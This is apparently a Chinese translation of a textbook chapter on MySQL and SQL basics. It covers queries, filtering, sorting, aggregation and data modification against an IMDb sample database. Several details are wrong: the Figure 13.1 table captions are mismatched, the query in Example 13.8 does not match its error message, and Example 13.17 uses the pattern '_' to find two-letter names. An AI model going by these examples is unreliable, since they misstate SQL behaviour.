要在 Web 服务器上使用数据库，必须安装一种称为关系数据库管理系统（RDBMS）的软件。有许多商业数据库管理系统，例如 Oracle 公司的 Oracle、IBM 的 DB2 和 Microsoft 的 SQL Server。还有非常好的开源 RDBMS 软件包，包括来自 Sun Microsystems 的 PostgreSQL 和 MySQL。你选择哪种 RDBMS 取决于你的需求和预算。我们更喜欢 MySQL，因为它是一个简单、可靠、免费、开源的产品，被许多行业领导者使用。

在本章中，我们将使用互联网电影数据库（IMDb）的数据，该数据库存储关于电影、演员和导演的信息。例如，它有一个 actors 表，其中每一行代表一个或多部电影中出现的单个演员的信息。actors 表包含每个演员的名、姓和性别列。

> **query**
> 对提交给数据库的数据请求。

由于数据库可能包含成千上万甚至数百万行数据，编写一个遍历每一行来查找特定数据片段的程序是不切实际的。相反，你通过发送一个称为查询的请求，要求 RDBMS 为你搜索数据库。查询可以被视为一种声明性语句，例如，“显示所有名为 Jessica 的演员的行”，或“显示 2005 年发行的所有电影的标题。”

一些学生对数据库和表之间的区别感到困惑。数据库是一个或多个表的集合。IMDb 包含 actors、movies、directors 等表。

学生们也常对数据库和电子表格（例如 Microsoft Excel）之间的区别感到困惑。两者都在二维表中存储数据，但各自针对不同的用途进行了优化。电子表格通常用于较少量的数据，以便在图表或报告中查看。数据库用于大量数据，以便搜索或用于快速计算。还存在结构差异：数据库行是无序的（但可以按多种顺序检索）；数据库列存储特定类型的数据；数据库不允许交换行和列，确保行是对象，列和属性是属性。

### 13.1.1 动机

到目前为止，我们一直使用简单文件来存储 Web 应用程序的数据。你可能会想知道为什么需要数据库。与常规文件相比，数据库提供了以下优势：

- **强大。** 使用数据库，你可以快速轻松地得出复杂问题的答案，例如，“有多少客户同时购买了尿布和啤酒？”或，“过去两个月中除了查看存款外没有任何活动的用户账户是哪些？”
- **速度。** 数据库专门设计用于快速存储和过滤数据，即使数据量很大也是如此。例如，考虑一个拥有数十万名患者的医疗公司 Web 应用。如果使用文件存储数据，系统将不得不按顺序搜索医生正在治疗的特定患者。
- **可靠性。** 想象一下，一家大银行的 Web 应用正在将 1000 美元从一个客户账户转移到另一个账户，这时服务器断电。资金可能会丢失或被重复入账，这在专业系统中是不可接受的。数据库提供“事务”，保证任何执行的操作都会使数据保持在可靠状态。
- **并发性。** 数据库可以同时被成千上万甚至数百万用户访问，而普通文件系统在一个用户修改文件时通常会锁定整个文件。如果客户正在你的网上商店购物，你不希望锁定整个“购物车”文件，导致其他客户无法将商品添加到购物车中。
- **抽象性。** 数据库在数据和应用程序之间提供一个标准层，并使用程序员、应用程序和库都能理解的通用语言（SQL）。即使你能够创建一个与数据库具有类似功能的自定义文件系统，除了创建它的少数人之外，其他人都不会熟悉它。





## 13.1.2 示例数据库：imdb

图 13.1 显示了本章将使用的 imdb 数据库表格以及每个表格中的几行数据。表格可以包含数据和/或关于关系的信息。例如，roles 表包含关于哪些演员出演了哪些电影的关系信息。

| ID | 名 | 姓 | 性别 |
|---|---|---|---|
| 172424 | Mel | Gibson | M |
| 666662 | Scarlett | Johansson | F |

### 演员
| ID | 名 | 姓 |
|---|---|---|
| 15901 | Francis Ford | Coppola |
| 78273 | Quentin | Tarantino |

| 导演 ID | 类型 | 概率 |
|---|---|---|
| 15901 | Mystery | 0.0689655 |
| 78273 | Romance | 0.125 |

### 导演
| ID | 名称 | 年份 | 排名 |
|---|---|---|---|
| 46169 | Braveheart | 1995 | 8.3 |
| 194874 | Lost in Translation | 2003 | 8 |

### 导演类型
| 导演 ID | 电影 ID |
|---|---|
| 15906 | 194874 |
| 28395 | 46169 |

### 电影
| 演员 ID | 电影 ID | 角色 |
|---|---|---|
| 172424 | 46169 | William Wallace |
| 666662 | 194874 | Charlotte |

### 电影导演
| 电影 ID | 类型 |
|---|---|
| 46169 | Action |
| 194874 | Drama |

角色
电影类型

图 13.1 imdb 数据库表格

如果您选择在自己的计算机上设置 MySQL，可以从本书的配套网站下载 imdb 数据库（以及本章使用的其他数据库）。在下一节中，我们将重点介绍编写查询以在此数据库中搜索信息，并简要讨论添加、更新和删除数据，以让您了解数据操作的基本情况。

## 自我检查

- 1. 什么是关系数据库？数据在关系数据库中是如何组织的？
- 2. 在 RDBMS 中，表、列和行的另一个名称是什么？
- 3. 列举几种现有的 RDBMS。哪些是商业的？哪些是开源的？
- 4. 如果我们想了解哪些演员出演过一部或多部喜剧电影，可能会查看 imdb 数据库中的哪些表？
- 5. 无论使用哪种软件，在 SQL 中可以利用的 RDBMS 标准功能有哪些？

## 13.2 SQL

数据库查询使用一种名为结构化查询语言（Structured Query Language，SQL）的标准声明式语言编写，由 ISO（国际标准化组织）维护为国际标准。SQL 提供了一种与 RDBMS 软件交互的标准方式，用于定义、管理和搜索数据。不幸的是，每个 RDBMS 厂商对该语言都有略有不同的实现和独特的扩展，但大部分常见语法在所有系统中都是等效的。本书中展示的 SQL 代码将在 MySQL 和其他主要软件上正常工作。

SQL 提供以下功能：

- 查询：从数据库中检索所需信息
- 数据操作：在表中添加、更新和删除数据
- 事务：确保数据始终处于一致状态
- 数据定义：创建和修改表的结构
- 数据控制：指定对数据库访问的权限

SQL 与大多数其他编程语言不同，因为它是一种声明式编程语言，而不是命令式编程语言。在 Java、C 或 JavaScript 等命令式编程语言中，您会告诉计算机如何逐步执行所需的计算。在 SQL 等声明式语言中，我们向计算机描述想要什么，而不是如何做。在我们的 SQL 语句中，我们会告诉 RDBMS，“我要满足以下条件的数据”，然后 RDBMS 会想出获取这些数据的最佳方式。

由于 SQL 是一种声明式编程语言，编写 SQL 归结为编写称为语句的命令，而不是程序、脚本或函数。语句由若干子句组成。每个子句都以 SQL 关键字开头。图 13.2 显示了基本 SQL 语句的组成部分。暂时不必担心具体细节——我们将在后续章节中逐步拆解。

**语句**
一条 SQL 命令。语句用于执行对数据库表的查询和更改。

**子句**
SQL 语句的一个组成部分。有些是可选的。

![](img/b9238616310716971170a44e5b96fc70_510_0.png)

### 13.2.1 连接到 MySQL

最终我们将使用服务器端编程语言编写代码来连接数据库并查询它。但该代码将包含 SQL 语句，在开始编写此类代码之前，我们应该在尽可能简单的环境中练习原生 SQL 语法。练习 SQL 查询的最简单方法是使用 SSH 终端程序登录到 Web 服务器，将命令直接输入到 MySQL 命令行解释器中，并查看结果。

首先，您需要连接到一个带有可查询数据库的 MySQL 数据库服务器。可能已经为您设置好了一个数据库服务器，您拥有其凭据（用户名和密码）。如果没有，您可以从本章参考部分列出的 MySQL 网站在自己的计算机上安装 MySQL。

首先，登录托管 MySQL 数据库的服务器。登录服务器后，您应该能够连接到 MySQL。

- 运行计算机上的 SSH 或终端程序并连接到数据库服务器。
- 运行 mysql 程序启动 MySQL 客户端。在提示时输入密码。
- 在 mysql> 提示符下，键入 SQL 查询并按 Enter 查看结果。

示例 13.1 显示了 mysql 命令行解释器程序的语法。-u 选项指定要使用的 MySQL 用户名。-p 选项指定您的用户需要密码。成功登录后，您应该会看到一些介绍性信息，随后是一个 mysql> 提示符，您现在可以在其中键入查询。图 13.3 显示了一个 Windows 系统上的外观。

```
mysql -u username -p
```

示例 13.1 MySQL 命令行语法模板

![](img/b9238616310716971170a44e5b96fc70_511_0.png)

图 13.3 通过 SSH 连接到数据库服务器

您可以随时在 MySQL 提示符下输入 QUIT 或 \q 退出 MySQL 客户端。

### 13.2.2 数据库/表信息

| SQL 语句 | 含义 |
|---|---|
| SHOW DATABASES; | 列出此服务器上所有可用的数据库 |
| USE database; | 选择要用作查询目标的数据库 |
| SHOW TABLES; | 列出当前数据库中的所有表（必须先 USE 一个数据库） |
| DESCRIBE table; | 列出表中列的信息（必须先 USE） |

表 13.1 用于数据库/表信息的 SQL 语句

成功登录 MySQL 后，必须选择要查询的数据库。您可以通过键入 SHOW DATABASES 语句来查找服务器上所有可用数据库的名称。示例 13.2 显示了在我们的 IMDb 服务器上调用此命令的示例。

```
mysql> SHOW DATABASES;
+--------------------+
| Database         |
+--------------------+
| information_schema |
| animalgame       |
| imdb             |
| imdb_small       |
| mysql            |
| simpsons         |
| world            |
+--------------------+
7 rows in set (0.01 sec)
```

示例 13.2 SHOW DATABASES 命令

SHOW DATABASES 是我们的第一条 SQL 语句。所有语句都由一系列 SQL 关键字和运算符组成，以分号和换行（按 Enter 键）结尾。关键字不需要大写，但许多程序员为了保持一致性和良好的风格会这样做。

要选择要查询的数据库，请使用 USE 语句。在本章剩余部分中，我们将使用 imdb_small 数据库，因此您可以将示例 13.3 中的文本输入到 MySQL 客户端。如果要查询的数据库成功选定，您将看到 Database changed 消息。

```
mysql> USE imdb_small;
Database changed
```

示例 13.3 USE 命令

MySQL 还具有允许您获取数据库中表信息的命令。第一个是 SHOW TABLES 命令，它列出所选数据库中的所有表。示例 13.4 显示了 imdb_small 数据库上 SHOW TABLES 命令的输出。





```
mysql> USE imdb_small;
Database changed
mysql> SHOW TABLES;
+----------------------+
| Tables_in_imdb_small |
+----------------------+
| actors               |
| directors            |
| directors_genres     |
| movies               |
| movies_directors     |
| movies_genres        |
| roles                |
+----------------------+
7 rows in set (0.00 sec)
```

### 示例 13.4 SHOW TABLES 命令

如果要获取特定表的列信息，可以使用 DESCRIBE 命令。该命令对 directors 表的输出如示例 13.5 所示。

```
mysql> DESCRIBE directors;
+-------------+---------------+------+-----+---------+-------+
| Field       | Type          | Null | Key | Default | Extra |
+-------------+---------------+------+-----+---------+-------+
| id          | int(11)       | NO   | PRI | 0       |       |
| first_name  | varchar(100)  | YES  |     | NULL    |       |
| last_name   | varchar(100)  | YES  |     | NULL    |       |
+-------------+---------------+------+-----+---------+-------+
3 rows in set (0.03 sec)
```

### 示例 13.5 DESCRIBE 命令

DESCRIBE 输出包含六列，但目前我们只关注前两列。Field 列列出列的名称。第二列 Type 指出每列中数据的类型。在示例中，id 是最多 11 字节的整数，first_name 是最多 100 个字符的字符串。我们将在数据库设计附录中更详细地讨论 SQL 数据类型。

## 13.2.3 SELECT 语句

查询是最常用的 SQL 操作。要执行查询，需使用 SELECT 语句，它从指定表中检索信息，并在另一个表中返回查询结果。SELECT 语句的基本语法如示例 13.6 所示。

```
SELECT column1, column2, ..., columnN
FROM        table
```

### 示例 13.6 SELECT 语句语法模板

在 SELECT 子句中，你指定希望在查询结果中看到的表列。在 FROM 子句中，你指定要查询的表。示例 13.7 展示了一个查询，用于检索 imdb_small 数据库中 directors 表内所有导演的名和姓。

```
mysql> SELECT first_name, last_name
-> FROM directors;
+------------+-------------+
| first_name | last_name   |
+------------+-------------+
| Andrew     | Adamson     |
| Darren     | Aronofsky   |
| Zach       | Braff       |
| James (I)  | Cameron     |
| Ron        | Clements    |
| Ethan      | Coen        |
| Joel       | Coen        |
| ...        | ...         |
| Paul (I)   | Verhoeven   |
| Andy       | Wachowski   |
| Larry      | Wachowski   |
+------------+-------------+
33 rows in set (0.00 sec)
```

### 示例 13.7 简单的 SELECT 语句（部分行已省略）

尽管 SQL 关键字和列名不区分大小写，但在 MySQL 和一些其他 RDBMS 程序中，数据库名和表名区分大小写。由于表名是小写 d 的 directors，我们在查询中会小心按此方式输入。

直到输入分号后跟换行，SQL 语句才被视为完成。在上述示例中，我们在 last_name 后按下了 Enter。解释器移至第二行，并在下一行前加上 -> 箭头标记，以指示查询仍未完成。一旦我们在 directors 后输入分号并按下 Enter，查询即被执行。

尽管 SQL 关键字和列名不区分大小写，但数据库名和表名有时会区分。这取决于托管 MySQL RDBMS 的数据库服务器底层操作系统。在某些操作系统（例如 Windows）中，数据库名和表名不区分大小写，但在其他操作系统（例如大多数 Unix 变体）中，数据库名和表名区分大小写。我们的 imdb_small 数据库存储在运行 Fedora Linux 操作系统的服务器上，因此大小写敏感是一个问题。示例 13.8 显示了当我们将 directors 表的 d 大写化后运行前一查询时的结果。

常见错误
数据库/表大小写不正确。

![](img/b9238616310716971170a44e5b96fc70_514_0.png)

```
mysql> SELECT first_name, last_name
-> FROM directors;
ERROR 1146 (42S02): Table 'imdb_small.Directors' doesn't exist
```

### 示例 13.8 常见错误：数据库或表名大小写不正确

轻易就可能错误地大写表名或库名，但你得到的错误消息不会告诉你这就是问题所在。它会告诉你数据库或表不存在。在你惊慌失措并认为数据丢失之前，请先检查数据库和表名的大小写。

可以使用 * 作为通配符来指定表的所有列。示例 13.9 中的查询显示了 imdb_small 数据库中关于 directors 的所有信息，包括 id、first_name 和 last_name 列。返回的行数相同（33 行），但每行包含更多列。

```
mysql> SELECT *
-> FROM directors;
+----+------------+-----------+
| id | first_name | last_name |
+----+------------+-----------+
| 429 | Andrew | Adamson |
| 2931 | Darren | Aronofsky |
| ... | ... | ... |
| 83617 | Larry | Wachowski |
+----+------------+-----------+
33 rows in set (0.00 sec)
```

### 示例 13.9 带 * 通配符的 SELECT 语句

### DISTINCT 修饰符

为防止 SELECT 语句在结果中返回重复项，可以使用 DISTINCT 修饰符。使用 DISTINCT 修饰符的语法如示例 13.10 所示。

```
SELECT DISTINCT column(s)
FROM table
```

### 示例 13.10 DISTINCT 修饰符语法模板

例如，从示例 13.7 可以看出，我们的数据库中有些导演的姓氏相同，例如 Coen。示例 13.11 中的查询给出了所有导演的唯一姓氏。

```
mysql> SELECT DISTINCT last_name
-> FROM directors;
+-----------+
| last_name |
+-----------+
| Adamson |
| Aronofsky |
| Braff |
| Cameron |
| Clements |
| Coen |
| Coppola |
| ... |
| Verhoeven |
| Wachowski |
+-----------+
30 rows in set (0.00 sec)
```

### 示例 13.11 DISTINCT 修饰符

请注意，现在只返回了 30 行，而非 33 行。这是因为 Coen、Coppola 和 Wachowski 这几个姓氏现在只有一份副本。如果在 SELECT DISTINCT 后指定多个列，查询将剔除所有列均与已返回记录重复的记录。

## 13.2.4 使用 WHERE 子句过滤结果

迄今为止，我们的查询返回了数据库表中的所有行。更常见的是，你只想要满足特定条件的行。这是通过使用 WHERE 子句实现的，WHERE 子句由若干指定条件以限制返回哪些行的谓词组成。在 SQL 中，谓词是求值为 true、false 或 unknown 的逻辑表达式。WHERE 子句的语法如示例 13.12 所示。

谓词
一个逻辑表达式或条件。由一个运算符和一个或两个参数组成。

```
SELECT column1, column2, ..., columnN
FROM table
WHERE predicate(s)
```

### 示例 13.12 WHERE 子句语法模板

示例 13.13 中的查询搜索 1995 年发行的电影。

```
mysql> SELECT *
-> FROM movies
-> WHERE year = 1995;
```

| id | name | year | rank |
|---|---|---|---|
| 18979 | Apollo 13 | 1995 | 7.5 |
| 46169 | Braveheart | 1995 | 8.3 |

2 行，查询用时 0.00 秒

### 示例 13.13 WHERE 子句

上面的示例使用等号运算符 = 来过滤查询返回的行。这与大多数编程语言中的 == 或 === 运算符类似。表 13.2 汇总了其他常用运算符。本章参考部分中的 MySQL 函数和运算符参考列出了所有可用运算符。

| 运算符 | 描述 |
| :--- | :--- |
| = | 等于 |
| > | 大于 |
| >= | 大于或等于 |
| < | 小于 |
| <= | 小于或等于 |
| <> | 不等于 |
| AND (or &&) | 逻辑 AND |
| BETWEEN min AND max | 特定范围内的值 |
| IN(value1, ..., valueN) | 检查值是否在一组值中 |
| LIKE pattern | 匹配模式的值 |
| NOT (or !) | 否定 |
| OR (or ||) | 逻辑 OR |

### 表 13.2 SQL 逻辑运算符

### BETWEEN、IN 和 LIKE 运算符

大多数运算符的工作方式与示例 13.13 相同，但 BETWEEN、IN 和 LIKE 需要更多说明。BETWEEN 可用于检查值是否在某个范围内。例如，示例 13.14 中的查询搜索 1995 年至 1999 年间发行的电影。请注意，它是包含边界的，并返回 1995 年和 1999 年发行的电影。

```
mysql> SELECT *
-> FROM movies
-> WHERE year BETWEEN 1995 AND 1999;
```

| id | name | year | rank |
| :--- | :--- | :--- | :--- |
| 18979 | Apollo 13 | 1995 | 7.5 |
| 46169 | Braveheart | 1995 | 8.3 |
| 109093 | Fargo | 1996 | 8.2 |
| 112290 | Fight Club | 1999 | 8.5 |
| 207992 | Matrix, The | 1999 | 8.5 |
| 238695 | Office Space | 1999 | 7.6 |
| 254943 | Pi | 1998 | 7.5 |
| 314965 | Stir of Echoes | 1999 | 7 |
| 333856 | Titanic | 1997 | 6.9 |
9 行，查询用时 0.00 秒

### 示例 13.14 BETWEEN 运算符

IN 运算符检查值是否是给定集合中的值之一。例如，示例 13.15 中的查询搜索 1995 年或 1999 年发行的电影（但不是两者之间）。





mysql> SELECT *
-> FROM movies
-> WHERE year IN (1995, 1999);

6 行，用时 0.00 秒

### 示例 13.15 IN 运算符

LIKE 运算符用于过滤字符串。LIKE 可与 % 通配符占位符一起使用，后者表示任何字符或字符序列。% 可按三种不同方式在字符串中指定模式，如表 13.3 所示。

| 用法 | 描述 |
|---|---|
| LIKE 'text%' | 以给定前缀开头的文本 |
| LIKE '%text' | 以给定后缀结尾的文本 |
| LIKE '%text%' | 包含给定子字符串的文本 |

### 表 13.3 带 % 通配符的 LIKE 运算符

示例 13.16 查找所有名字以 'cla' 开头的演员。LIKE 模式不区分大小写；尽管模式 'cla%' 是小写，但结果包含名字以大写 C 开头的行。

```
mysql> SELECT *
-> FROM actors
-> WHERE first_name LIKE 'cla%';

4 rows in set (0.00 sec)
```

### 示例 13.16 LIKE 运算符

% 匹配零个或多个字符，但 _ 占位符恰好匹配一个字符。示例 13.17 查找所有名字恰好包含两个字母的演员。

```
mysql> SELECT *
-> FROM actors
-> WHERE first_name LIKE '_';
```

| ID | 名 | 姓 | 性别 |
|---|---|---|---|
| 163893 | Ed | Gale | M |
| ... | ... | ... | ... |
| 275761 | Al | Lettieri | M |
| ... | ... | ... | ... |
| 434562 | Sy | Sher | M |
| 445292 | Ed | Snodderly | M |
| 461413 | Bo | Svenson | M |
| 477860 | Cy | Town | M |
| ... | ... | ... | ... |

13 行，用时 0.02 秒

### 示例 13.17 带 _ 通配符的 LIKE 运算符

## 将 AND 与 OR 与多个谓词结合

到目前为止，我们一直使用单个谓词来过滤查询。很多时候，您希望根据多个不同的条件获取一组结果。您可以通过使用 AND 和 OR 运算符将多个不同的谓词连在一起来实现这一点。例如，示例 13.18 中的查询检索所有制作于 1990 年至 2000 年之间且排名高于 8.5 的电影。

```
mysql> SELECT *
-> FROM movies
-> WHERE year BETWEEN 1990 AND 2000
-> AND rank > 8.5;
```

| ID | 名称 | 年份 | 排名 |
|---|---|---|---|
| 210511 | Memento | 2000 | 8.7 |
| 267038 | Pulp Fiction | 1994 | 8.7 |
| 297838 | Shawshank Redemption, The | 1994 | 9 |

3 行，用时 0.00 秒

### 示例 13.18 带有多个条件的 WHERE 子句

AND 的优先级高于 OR，但可以使用括号来强制指定优先级。MySQL 参考手册提供了运算符优先级的完整列表。

## 13.2.5 对结果排序：ORDER BY, LIMIT

如果您希望查询结果按特定顺序返回，可以使用 ORDER BY 子句请求此顺序。其语法如示例 13.19 所示。

```
SELECT column(s)
FROM table
WHERE predicate(s)
ORDER BY column(s) [ASC | DESC]
```

### 示例 13.19 ORDER BY 子句的语法模板

您列出希望按其对结果进行排序的列，结果将按这些列的顺序排序。如果列出多个列，数据将首先按第一个列排序，并使用后续列来打破平局。默认情况下，结果按升序（递增）顺序显示，但您可以通过在 ORDER BY 子句中的每个列后指定 ASC（升序）或 DESC（降序）来更改此设置。示例 13.20 按字母顺序列出所有导演的姓氏。

```
mysql> SELECT last_name
-> FROM directors
-> ORDER BY last_name;
```

| 姓氏 |
|-----------|
| Adamson |
| Aronofsky |
| Braff |
| ... |
| Verhoeven |
| Wachowski |

33 行，用时 0.00 秒

### 示例 13.20 ORDER BY 子句

示例 13.21 演示了按多个列排序：检索所有导演的名和姓，首先按姓氏升序（A-Z）排序，然后按名字降序（Z-A）排序。

```
mysql> SELECT *
-> FROM directors
-> ORDER BY last_name, first_name DESC;
```

| ID | 名 | 姓 |
|----|------------|-----------|
| 429 | Andrew | Adamson |
| 2931 | Darren | Aronofsky |
| 9247 | Zach | Braff |
| 11652 | James (I) | Cameron |
| 14927 | Ron | Clements |
| 15093 | Joel | Coen |
| 15092 | Ethan | Coen |
| 15906 | Sofia | Coppola |
| 15981 | Francis Ford | Coppola |
| ... | ... | ... |
| 83617 | Larry | Wachowski |
| 83616 | Andy | Wachowski |

33 行，用时 0.05 秒

### 示例 13.21 对多个列进行排序的 ORDER BY 子句

与 ORDER BY 有些类似的子句称为 LIMIT。LIMIT 子句接受一个整数参数 N，并将查询结果限制为仅返回查询的前 N 个结果。

```
mysql> SELECT *
    -> FROM directors
    -> ORDER BY last_name, first_name DESC
    -> LIMIT 3;
```

| ID | 名 | 姓 |
|---|---|---|
| 429 | Andrew | Adamson |
| 2931 | Darren | Aronofsky |
| 9247 | Zach | Braff |

3 行，用时 0.01 秒

### 示例 13.22 LIMIT 子句

## 13.2.6 聚合数据：GROUP BY, HAVING

有时您希望对一组结果收集聚合数据。例如，假设您想知道每年发行的所有电影的平均评分，以帮助找出哪一年的整体电影制作“最好”。您可以在服务器上的代码中手动自行计算，但 SQL 有命令可以为您完成此操作。SQL 中有特殊的聚合函数，可对结果集中的所有行执行汇总计算。表 13.4 汇总了这些特殊函数。

| AVG | COUNT | GROUP_CONCAT | MAX |
|---|---|---|---|
| MIN | STD (or STDDEV) | SUM | VARIANCE |

### 表 13.4 SQL 聚合函数

这些聚合函数被插入到查询中，就好像它们是列名一样。对它们执行 SELECT 会导致查询将它们作为列包含在内。示例 13.23 演示了使用 AVG 函数来了解自 2000 年以来发行的所有电影的平均评分。示例 13.24 显示排名至少为 8.8 的电影数量。（在小型 IMDB 数据集中有三部：教父、肖申克的救赎和星球大战。）

```
mysql> SELECT AVG(rank) FROM movies WHERE year >= 2000;
+-------------+
| AVG(rank)   |
+-------------+
| 7.76666673024495 |
+-------------+
1 row in set (0.00 sec)
```

### 示例 13.23 使用 SQL 聚合函数

```
mysql> SELECT COUNT(*) FROM movies WHERE rank >= 8.8;
+----------+
| COUNT(*) |
+----------+
|        3 |
+----------+
1 row in set (0.00 sec)
```

### 示例 13.24 使用 COUNT 聚合函数

## GROUP BY 子句

假设我们想找出每年发行的电影的平均排名。要实现此目标，我们需要另一段语法。SQL GROUP BY 子句修改聚合函数的行为，使其不再将每行的值聚合为一个结果，而是查找给定列中具有相同值的所有行，并将这些行聚合为一个结果，从而使每个唯一列值都有一个聚合结果。示例 13.25 演示了其一般语法。

```
SELECT column1, column2, ..., columnN
FROM table
GROUP BY column;
```

### 示例 13.25 GROUP BY 子句的语法模板

例如，如果按 year 分组，则会合并同一年发行的所有电影；如果按 rank 分组，则会合并排名相同的所有电影；以此类推。示例 13.26 显示了满足我们原始意图的查询。请注意，我们同时选择 year 和 AVG 结果作为列，以便我们可以知道哪个聚合结果对应哪一年。

```
mysql> SELECT year, AVG(rank) FROM movies WHERE year >= 2000 GROUP BY year;
+------+----------------+
| year | AVG(rank)      |
+------+----------------+
| 2000 | 7.42500007152557 |
| 2001 | 7.50000015894572 |
| 2003 | 8.16666666666667 |
| 2004 | 8.25           |
| 2005 | 7.9            |
+------+----------------+
5 rows in set (0.00 sec)
```

### 示例 13.26 将 GROUP BY 与聚合结果一起使用

如果您想对聚合列进行排序，或在查询的其他地方使用它们的值，最好使用之前用于命名表和列的相同语法为它们命名。例如，要将 AVG 结果称为 average 并按该顺序排序，您可以编写：

```
SELECT year, AVG(rank) average FROM movies WHERE year >= 2000
GROUP BY year ORDER BY average;
```





## HAVING 子句

前面查询中所示的聚合列有一个特点：它们不能用于在 WHERE 子句中过滤结果。例如，假设我们想将之前的年度电影平均排名限制为仅显示平均值高于 8.0 的年份。尝试在 WHERE 子句中包含平均列会导致语法错误。

```
mysql> SELECT year, AVG(rank) average FROM movies
-> WHERE year >= 2000 AND average >= 8.0
-> GROUP BY year;
ERROR 1054 (42S22): Unknown column 'average' in 'where clause'
```

解决此问题的方法是使用另一个名为 HAVING 的 SQL 子句。HAVING 子句的功能与 WHERE 子句基本相同，区别在于它接受聚合函数和列。使用 HAVING 子句的前一查询的正确版本如示例 13.27 所示。

```
mysql> SELECT year, AVG(rank) average FROM movies
-> WHERE year >= 2000
-> GROUP BY year
-> HAVING average >= 8.0;
+------+------------------+
| year | average          |
+------+------------------+
| 2003 | 8.16666666666667 |
| 2004 | 8.25             |
+------+------------------+
```

### 示例 13.27 使用 HAVING 子句过滤聚合数据

MySQL 对查询中各子句的顺序有些讲究。接受的顺序是 SELECT，然后是 FROM，然后是 WHERE，然后是 GROUP BY，然后是 HAVING，然后是 ORDER BY 或 LIMIT。其他顺序可能会导致语法错误。

## 13.2.7 修改数据：INSERT、UPDATE 和 DELETE

除了使用 SQL 编写查询外，您还可以使用 SQL 通过 INSERT、UPDATE 和 DELETE 语句执行数据操作，例如添加、更新和删除数据。您的数据库管理员可能已为您的 MySQL 用户帐户关闭了这些功能，因为如果许多人共享同一数据库，您的更改会影响其他人。不过，我们将简要介绍 SQL 中的数据操作，让您了解其大致情况。

INSERT 语句用于向数据库表中添加新行。向数据库表添加单行的语法如示例 13.28 所示。[] 中列出的列名为可选项；如果省略，命令将假设列出的第一个值进入第一列，以此类推。

```
INSERT INTO table [(column1, column2, ..., columnN)]
VALUES (value1, value2, ..., valueN)
```

### 示例 13.28 INSERT INTO 语句的语法表

VALUES 子句中列出的值必须与 INSERT INTO 子句中列出的列的顺序和数据类型匹配。示例 13.29 向 actors 数据库添加一行，然后查询新插入的行。

```
mysql> INSERT INTO actors (id, first_name, last_name, gender)
-> VALUES (723208, 'Jessica', 'Miller', 'F');
Query OK, 1 row affected (0.00 sec)
```

```
mysql> SELECT *
-> FROM actors
-> WHERE first_name = 'Jessica';
```

| id | first_name | last_name | gender |
|---|---|---|---|
| 723208 | Jessica | Miller | F |
| 789764 | Jessica | Shepherd | F |
| 791422 | Jessica | Siemens | F |

1 行在集中 (0.00 秒)

### 示例 13.29 INSERT 语句

如果愿意，在执行 INSERT 时可以省略列名，在这种情况下，您编写的值将隐式映射到表列的声明顺序中：

```
mysql> INSERT INTO actors
-> VALUES (723208, 'Jessica', 'Miller', 'F');
```

示例 13.30 所示的 UPDATE 语句用于修改数据库表中的数据。

```
UPDATE table
SET column1 = value1, column2 = value2, ..., columnN = valueN
WHERE predicate(s)
```

### 示例 13.30 UPDATE 语句的语法模板

示例 13.31 将我们之前插入的行修改为包含名为 'Marty Stepp' 的男演员，然后查询更新后的行。

```
mysql> UPDATE actors
-> SET first_name = 'Marty', last_name = 'Stepp', gender = 'M'
-> WHERE id = 723208;
Query OK, 1 row affected (0.00 sec)
Rows matched: 1  Changed: 1  Warnings: 0
```

```
mysql> SELECT *
-> FROM actors
-> WHERE id = 723208;
```

| id | first_name | last_name | gender |
|---|---|---|---|
| 723208 | Marty | Stepp | M |

1 行在集中 (0.00 秒)

### 示例 13.31 UPDATE 语句

示例 13.32 所示的 DELETE 语句用于从数据库表中删除行。

```
DELETE
FROM table
WHERE condition(s)
```

### 示例 13.32 DELETE FROM 语句的语法模板

示例 13.33 删除我们插入并修改的那一行，因为我们这些卑微的作者只是想当电影明星的业余人士，不应该出现在真实数据集中。

```
mysql> DELETE
-> FROM actors
-> WHERE id = 723208;
Query OK, 1 row affected (0.00 sec)
```

### 示例 13.33 DELETE FROM 语句

UPDATE 和 DELETE 语句的可选 WHERE 子句用于筛选要更新或删除的行，其用法与 SELECT 语句中的相同。如果在 UPDATE 和 DELETE 语句中不包含 WHERE 子句，则表中的所有行都将被修改或删除。这可能不是您想要的，因此请务必在 WHERE 子句中包含适当的谓词。

UPDATE 和 DELETE 语句非常持久；一旦更新或删除数据，撤销起来非常麻烦。此外，在更改提交之前，没有确认消息询问您是否确定要更新或删除。因此值得再次强调，在使用 UPDATE 和 DELETE 语句之前，请确保已在 WHERE 子句中正确筛选要修改或删除的行。您可能希望先使用测试查询 SELECT 那些行，然后再对其进行操作或删除。

## 自我检查

- 6. 解释声明式编程语言和命令式编程语言之间的区别。分别举例。
- 7. 描述 SQL 语句的结构。
- 8. 哪个 SQL 语句允许您查看可以查询的数据库？
- 9. 哪个 SQL 语句允许您查看数据库中的表？
- 10. 用英语描述以下查询将返回什么：
- mysql> SELECT last_name
- -> FROM actors
- -> WHERE first_name = 'Ed';
- 11. 用英语描述以下查询将返回什么：
- mysql> SELECT year
- -> FROM movies
- -> WHERE name LIKE '%star%'
- -> ORDER BY year ASC;
- 12. 编写将返回所有名称只有两个字母的电影的查询。
- 13. 编写一个查询，返回所有姓氏以 W 开头的女演员的名字。
- 14. 编写一个查询，返回 2000 年之后制作且评分在 7 到 8 之间的所有电影。
- 15. 编写将 Brad Pitt 的名字更新为与您相同的查询。

## 13.3 多表查询

到目前为止，我们的查询都是从单个表中选择来回答简单问题，但当查询涉及多个表时，数据库查询才真正变得有趣。我们将使用 imdb 数据库来回答诸如“显示所有参演过恐怖电影的演员”、“谁在《阿波罗13号》中扮演了尼尔·阿姆斯特朗？”或“谁执导了《Pi》？”之类的查询。所有这些都可以使用我们的 imdb_small 数据库来回答，但我们需要连接多个表的数据。例如，如果我们想知道哪些演员参演过恐怖电影，我们需要将演员与其角色连接，将角色与电影和类型连接，以此类推。

### 13.3.1 笛卡尔积

SQL JOIN 关键字将两个或多个表连接成一个更大的组合结果。示例 13.34 显示了一个将 actors 和 movies 表连接在一起的查询。这不完全是我们想要的，因为它包含所有列出的表之间的所有可能行组合，也就是所谓的表的笛卡尔积。这通常非常大，因为返回的行数将是每个包含表的行数的乘积（在我们的示例中为 1907 名演员 x 36 部电影 = 超过 68,000 行）。

```
mysql> SELECT * FROM actors JOIN movies;
```

| id | first_name | last_name | gender | id | name | year | rank |
|---|---|---|---|---|---|---|---|
| 933 | Lewis | Abernathy | M | 10920 | Aliens | 1986 | 8.2 |
| 933 | Lewis | Abernathy | M | 17173 | Animal House | 1978 | 7.5 |
| 933 | Lewis | Abernathy | M | 18979 | Apollo 13 | 1995 | 7.5 |
| 933 | Lewis | Abernathy | M | 30959 | Batman Begins | 2005 | NULL |
